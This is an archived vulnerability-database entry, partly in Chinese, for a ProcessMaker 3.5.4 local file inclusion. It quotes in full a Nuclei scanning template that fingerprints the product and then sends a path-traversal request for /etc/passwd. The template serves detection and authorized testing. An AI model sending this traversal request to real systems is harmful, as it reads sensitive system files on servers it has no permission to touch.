---
title: 'processmaker-lfi: ProcessMaker <=3.5.4 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ProcessMaker
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/processmaker-lfi.yaml
biupoc_url: https://poc.biu.life/ti/3w1zvNOL9KKc4YNVUBkstYkISVJPQbcy8_3b3KaLG4F3aaACioQZYZlWRsdFfNL9eTFQJtP23OUDvgdlUSy2cF2fYRee4EyBxylKqEzz
references:
- https://www.exploit-db.com/exploits/50229
- https://github.com/projectdiscovery/nuclei-templates/issues/8442
- https://s4e.io/tools/processmaker-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/processmaker-lfi.yaml
---

# processmaker-lfi: ProcessMaker <=3.5.4 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3w1zvNOL9KKc4YNVUBkstYkISVJPQbcy8_3b3KaLG4F3aaACioQZYZlWRsdFfNL9eTFQJtP23OUDvgdlUSy2cF2fYRee4EyBxylKqEzz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ProcessMaker
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ProcessMaker 3.5.4 and prior is vulnerable to local file inclusion.

## PoC

```yaml
id: processmaker-lfi

info:
  name: ProcessMaker <=3.5.4 - Local File Inclusion
  author: KrE80r
  severity: high
  description: ProcessMaker 3.5.4 and prior is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/50229
    - https://www.processmaker.com
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: processmaker,lfi,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: body
        words:
          - "ProcessMaker"
          - "processmaker_login.png"
        condition: and

  - raw:
      - |
        GET /../../../..//etc/passwd HTTP/1.1
        Host: {{Hostname}}

    unsafe: true

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502203d5870ffc2c2b960fdbc415f8416a9b9b2f56792a75808c6d6b884b4e1ed0fdd022100ed5355838a04329db06c52690c56d9b455519e0b5eec1ec2806d4b36cddac8ae:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_processmaker-lfi-processmaker-3-5-4-local-file-inclusion.yaml`](../../pocs/2025/2025_processmaker-lfi-processmaker-3-5-4-local-file-inclusion.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/50229
- https://github.com/projectdiscovery/nuclei-templates/issues/8442
- https://s4e.io/tools/processmaker-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/processmaker-lfi.yaml
